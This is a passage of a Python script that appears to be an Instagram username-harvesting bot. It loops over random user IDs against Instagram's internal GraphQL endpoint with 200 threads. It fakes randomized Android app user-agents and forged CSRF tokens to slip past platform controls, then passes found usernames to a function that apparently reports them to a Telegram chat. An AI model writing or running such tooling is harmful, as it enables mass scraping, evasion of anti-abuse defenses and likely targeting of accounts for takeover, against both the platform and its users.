        for lower, upper, year in CONFIG["id_ranges"]:
            if lower <= user_id <= upper:
                return year
        return 2023
    except Exception:
        return 2023

def get_date_range():

    min_id = 17750001
    max_id = 78313496938
    return min_id, max_id

def sinsta(min_id, max_id, token, chat_id):
    session = requests.Session()

    while True:
        try:

            user_id = random.randrange(min_id, max_id)
            rnd = str(random.randint(2500000000, 21254029834))
            user_agent = "Instagram 311.0.0.32.118 Android (" + ["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"][random.randint(0, 5)] + "; " + str(random.randint(100, 1300)) + "dpi; " + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; " + ["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME"][random.randint(0, 11)] + "; SM-T" + rnd + "; SM-T" + rnd + "; qcom; en_US; 545986" + str(random.randint(111, 999)) + ")"

            csrf_token = ''.join(random.choices(string.ascii_letters + string.digits, k=32))

            headers = {
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://www.instagram.com',
                'user-agent': user_agent,
                'x-csrftoken': csrf_token,
            }

            data = {
                'variables': json.dumps({
                    "id": str(user_id),
                    "location_id": "",
                    "shared_entity_id": "",
                    "shid": "",
                    "skip_location": True,
                    "skip_sharer": True,
                    "skip_user": False
                }),
                'doc_id': '23907016675582737',
            }

            resp = session.post('https://www.instagram.com/graphql/query', headers=headers, data=data, cookies={'csrftoken': csrf_token})

            if resp.status_code == 200:
                result = resp.json()
                if 'data' in result and result['data'] and 'fetch__XDTUserDict' in result['data']:
                    user_info = result['data']['fetch__XDTUserDict']

                    if user_info and user_info.get('username'):
                        username = user_info['username']
                        pk = user_info.get('pk', user_id)
                        user = {'pk': pk, 'username': username}


                        cinstagram(username, token, chat_id, user, session)
        except Exception:
            continue

# BOT TOKEN AND CHAT ID AUTHENTICATION 
B = '\x1b[96m'
W = '\x1b[97m'
R = '\x1b[91m'
G = '\x1b[92m'
Y = '\x1b[93m'
RS = '\x1b[0m'


def main():
    global TOKEN, CHAT_ID, ui_lang, min_followers

    os.system('cls' if os.name == 'nt' else 'clear')

    print(f"""
{R}╔══════════════════════════════════════╗
{R}║{W}      ✦ 𝐁𝐎𝐓 • 𝐂𝐎𝐍𝐅𝐈𝐆𝐔𝐑𝐀𝐓𝐈𝐎𝐍 ✦      {R}║
{R}╚══════════════════════════════════════╝{RS}
""")

    print(
        f"{R}  ┌─ {W}⚡ 𝐁𝐎𝐓 𝐓𝐎𝐊𝐄𝐍"
        f"\n{R}  └──➤ {RS}",
        end=""
    )
    TOKEN = input().strip()

    print(
        f"\n{R}  ┌─ {W}⚜️ 𝐂𝐇𝐀𝐓 𝐈𝐃"
        f"\n{R}  └──➤ {RS}",
        end=""
    )
    CHAT_ID = input().strip()

    print(f"\n{R}══════════════════════════════════════{RS}")

    if not TOKEN or not CHAT_ID:
        print(f"{R}❌ 𝐄𝐑𝐑𝐎𝐑: Token or Chat ID are empty.{RS}")
        sys.exit(1)

    print(f"{G}✅ 𝐁𝐎𝐓 𝐂𝐎𝐍𝐅𝐈𝐆𝐔𝐑𝐀𝐓𝐈𝐎𝐍 𝐂𝐎𝐌𝐏𝐋𝐄𝐓𝐄{RS}")
    print(f"{B}👑 𝐇𝐀𝐐𝐎𝐎𝐐 𝐌𝐀𝐙𝐀𝐉𝐈{RS}")


    min_followers = 0

    global ABOUT_SESSION_ID, ABOUT_CSRF_TOKEN, ABOUT_DS_USER_ID, ABOUT_COOKIE_STR
    _next_about_session()
    about_refresh_tokens(ABOUT_COOKIE_STR)
    Thread(target=about_token_refresher, daemon=True).start()


    min_id, max_id = 17750001, 279760000
    # gtokens()  <--- Gmail ke liye tha, ab hata diya
    Thread(target=ustats, daemon=True).start()

    MAX_WORKERS = 200
    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
        futures = [
            executor.submit(sinsta, min_id, max_id, TOKEN, CHAT_ID)
            for _ in range(MAX_WORKERS)
        ]

        try:
            for future in as_completed(futures):
                try:
                    future.result()
                except:
                    pass
        except KeyboardInterrupt:
            executor.shutdown(wait=False, cancel_futures=True)
            sys.exit(0)

if __name__ == "__main__":
    main()
